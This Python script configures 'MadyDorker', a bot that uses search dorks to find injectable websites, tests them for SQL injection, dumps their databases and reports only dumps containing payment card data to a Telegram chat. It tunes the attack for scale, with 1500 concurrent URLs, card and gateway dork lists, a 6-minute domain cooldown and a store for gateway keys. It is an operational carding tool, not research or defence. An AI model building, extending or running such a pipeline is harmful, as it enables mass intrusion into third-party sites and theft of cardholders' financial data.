#!/usr/bin/env python3
"""
MadyDorker — VULNERABILITY SCANNER BOT  (v6.0 — SQLi-focused overhaul)
━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
Streamlined for one job: find injectable URLs → SQLi test → dump → extract cards.
All non-SQLi vuln scanners DISABLED to save timeout budget for what matters.
JS analysis, secret extraction, cookie/ecom noise: OFF.
"""

import os
from config_v3 import DorkerConfig
from main_v3 import main

def build_scanner_config() -> DorkerConfig:
    """Create a SQLi-focused scanner config — everything else stripped."""
    config = DorkerConfig()

    # ── Bot identity (separate scanner bot token) ──
    config.telegram_bot_token = os.getenv("SCANNER_BOT_TOKEN", "")
    config.telegram_chat_id = os.getenv("DORKER_CHAT_ID", "-1003720958643")
    config.telegram_group_id = os.getenv("DORKER_GROUP_ID", "-1003720958643")

    # ── Separate database to avoid lock contention ──
    config.sqlite_db_path = os.path.join(os.path.dirname(__file__), "dorker_scanner.db")

    # ═══════════════════════════════════════════════════════════
    # SQLi PIPELINE — the ONLY thing that matters
    # ═══════════════════════════════════════════════════════════
    config.sqli_enabled = True
    config.dumper_enabled = True
    config.union_dump_enabled = True
    config.auto_dump_nosql = True
    config.deep_crawl_sqli_limit = 15       # Test up to 15 crawl URLs for SQLi

    # ═══════════════════════════════════════════════════════════
    # DISABLE everything that burns timeout budget
    # Each disabled stage saves 2-10s per URL — adds up to 60s+
    # ═══════════════════════════════════════════════════════════
    config.dumper_blind_enabled = True       # Enabled — capped by blind_dump_timeout (90s)
    config.blind_dump_timeout = 90            # 90s hard cap per blind dump
    config.dumper_blind_max_rows = 10         # Only first 10 rows (blind is slow)
    config.dumper_blind_max_tables = 5        # Only top 5 tables
    config.port_scan_enabled = False         # ~5s wasted, irrelevant to SQLi
    config.oob_sqli_enabled = False          # Too slow, low yield
    config.xss_enabled = False               # Not finding cards
    config.ssti_enabled = False              # Not finding cards
    config.nosql_enabled = False             # Detection-only stage, auto_dump_nosql handles it
    config.lfi_enabled = False               # Not finding cards
    config.ssrf_enabled = False              # Not finding cards
    config.cors_enabled = False              # Not finding cards
    config.redirect_enabled = False          # Not finding cards
    config.crlf_enabled = False              # Not finding cards
    config.subdomain_enum_enabled = False    # Wastes 5-15s, rarely useful
    config.api_bruteforce_enabled = False    # Wastes 10-20s
    config.dir_fuzz_enabled = False          # Wastes 5-10s

    # ═══════════════════════════════════════════════════════════
    # KILL JS/SECRET NOISE — #1 source of Telegram flooding
    # ═══════════════════════════════════════════════════════════
    config.js_analysis_enabled = False       # Webpack noise, zero real secrets
    config.secret_extraction_enabled = False # Tutorial page junk
    config.cookie_extraction_enabled = False # Session cookies = noise
    config.cookie_hunter_enabled = False     # B3/gateway cookies = noise
    config.ecom_checker_enabled = False      # Platform detection = noise
    config.flaresolverr_fallback = False     # Disabled — unreliable

    # ── Keep useful features ──
    config.key_validation_enabled = True     # /checkkey manual validation
    config.ml_filter_enabled = True          # Filter junk URLs
    config.deep_crawl_enabled = True         # Crawl to find param URLs for SQLi
    config.waf_detection_enabled = True      # Skip heavily protected sites
    config.mady_bot_feed = True
    config.fast_precheck = True              # HEAD check — skip dead sites fast
    config.precheck_timeout = 5              # 5s precheck (was hardcoded 2s)
    config.cards_only_reporting = True       # ONLY report dumps with actual cards

    # ═══════════════════════════════════════════════════════════
    # DORKS — universal (no inurl: operators) for ALL 55 engines
    # ═══════════════════════════════════════════════════════════
    config.priority_dork_file = os.path.join(
        os.path.dirname(__file__), "params", "sqli_universal_dorks.txt"
    )
    config.extra_priority_dork_files = [
        os.path.join(os.path.dirname(__file__), "params", "sqli_card_dorks.txt"),
        os.path.join(os.path.dirname(__file__), "params", "gateway_priority_dorks.txt"),
    ]

    # ═══════════════════════════════════════════════════════════
    # TIMEOUTS — SQLi + dump needs real time budget
    # Pipeline: WAF(2s) + crawl(5s) + SQLi(12s) + enum(10s) + dump(60s) = ~89s
    # ═══════════════════════════════════════════════════════════
    config.url_process_timeout = 180         # 3min — enough for full SQLi+dump
    config.validation_timeout = 3
    config.deep_crawl_timeout = 3
    config.skip_crawl_if_has_params = True   # Skip crawl if URL already has params

    # ═══════════════════════════════════════════════════════════
    # PER-URL WORK — mine each URL for injectable endpoints
    # ═══════════════════════════════════════════════════════════
    config.deep_crawl_max_pages = 10
    config.deep_crawl_max_depth = 2
    config.deep_crawl_concurrent = 150
    config.deep_crawl_delay = 0.0

    # ═══════════════════════════════════════════════════════════
    # MASSIVE PARALLELISM
    # ═══════════════════════════════════════════════════════════
    config.concurrent_url_limit = 1500
    config.max_concurrent_validations = 1500
    config.sqli_max_concurrent = 300
    config.waf_max_concurrent = 500
    config.secret_max_concurrent = 500
    config.dork_batch_size = 250

    # ═══════════════════════════════════════════════════════════
    # CYCLING — burn through dorks fast
    # ═══════════════════════════════════════════════════════════
    config.search_delay_min = 0.01
    config.search_delay_max = 0.1
    config.cycle_delay = 1
    config.dorks_per_cycle = 5000
    config.cycle_max_urls = 50000
    config.cycle_max_time = 3600
    config.results_per_dork = 100

    # ═══════════════════════════════════════════════════════════
    # DOMAIN MANAGEMENT — aggressive, less cooldown
    # ═══════════════════════════════════════════════════════════
    config.domain_revisit_hours = 0.1        # 6min cooldown (was 1hr default)
    config.circuit_breaker_threshold = 10    # 10 fails before block (was 3)
    config.circuit_breaker_timeout = 1800
    config.min_content_length = 200

    # ═══════════════════════════════════════════════════════════
    # REPORTER — reduce blocking delay
    # ═══════════════════════════════════════════════════════════
    config.reporter_rate_limit = 0.05        # 50ms between messages (was 250ms)

    # ═══════════════════════════════════════════════════════════
    # URL PATH FILTERING — skip non-injectable URL patterns
    # ═══════════════════════════════════════════════════════════
    config.skip_url_path_patterns = [
        "/blog/", "/article/", "/articles/", "/news/", "/press-release",
        "/wiki/", "/help/", "/support/", "/faq/", "/about/", "/about-us",
        "/terms", "/privacy", "/legal/", "/policy/", "/cookie-policy",
        "/careers/", "/jobs/", "/hiring", "/job-posting",
        "/research/", "/whitepaper", "/case-study", "/case-studies",
        "/investor", "/annual-report", "/sustainability",
        "/tutorial", "/how-to/", "/guide/", "/learn/", "/course/",
        "/documentation/", "/docs/api", "/api-reference",
        "/forum/", "/community/", "/discussion",
        "/podcast/", "/video/", "/webinar", "/event/",
        "/press/", "/media/", "/newsroom",
        ".pdf", ".doc", ".docx", ".xls", ".xlsx", ".ppt", ".pptx",
        "/seller-handbook", "/art/", "/gallery/",
        "/science/article", "/abstract/", "/pubmed/",
        "/slide/", "/presentation/",
        "/recipe/", "/recipes/", "/calculator/", "/calculate",
        "/math/", "/finance/simple-interest", "/interest-calculator",
        "/coloring-pages", "/printable", "/crafts/",
        "/pin/", "/review/", "/reviews/",
        "/weather/", "/horoscope/", "/sitemap",
    ]

    # ── Storage/exports in scanner-specific dirs ──
    config.found_sites_file = os.path.join(os.path.dirname(__file__), "found_sites_scanner.json")
    config.seen_domains_file = os.path.join(os.path.dirname(__file__), "seen_domains_scanner.txt")
    config.vulnerable_urls_file = os.path.join(os.path.dirname(__file__), "vulnerable_urls_scanner.json")
    config.gateway_keys_file = os.path.join(os.path.dirname(__file__), "gateway_keys_scanner.json")
    config.dumper_output_dir = os.path.join(os.path.dirname(__file__), "dumps_scanner")

    return config


if __name__ == "__main__":
    main(build_scanner_config())
